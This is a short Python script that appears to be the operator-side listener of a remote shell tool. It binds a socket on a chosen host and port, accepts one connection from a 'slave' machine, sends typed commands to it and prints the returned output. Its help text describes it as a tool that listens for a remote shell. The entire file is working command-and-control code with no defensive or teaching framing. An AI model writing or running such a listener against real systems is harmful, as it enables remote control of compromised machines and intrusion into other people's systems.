import argparse
import socket

class shell:

    master = socket.socket()
    host = "0.0.0.0"
    port = 80

    def __init__(self, host, port):
        self.host = host
        self.port = port

    def bind(self):
        self.master.bind((self.host, self.port))
        self.master.listen(1)
        slave, address = self.master.accept()
        while True:
            print(">", end=" ")
            command = input()
            slave.send(command.encode())
            if command == "exit":
                # Master should expect a final message, then break
                output = slave.recv(5000)  # Receive the "Exiting shell." message
                print(output.decode())
                break  # Break out of the master's loop

            # Only attempt to receive output if a command was sent
            output = slave.recv(5000)
            print(output.decode())

def parse_args():
    parser = argparse.ArgumentParser(
        description="A tool that listens for a remote shell"
    )

    parser.add_argument('-hi', '--host',
                        type=str,
                        required=True,
                        help="Host address for the shell to listen to"
    )

    parser.add_argument('-p', '--port',
                        type=int,
                        required=True,
                        help="Port number for the shell to listen to")

    args = parser.parse_args()
    return args.host, args.port

if __name__ == "__main__":
    host, port = parse_args()
    s = shell(host, port)
    s.bind()


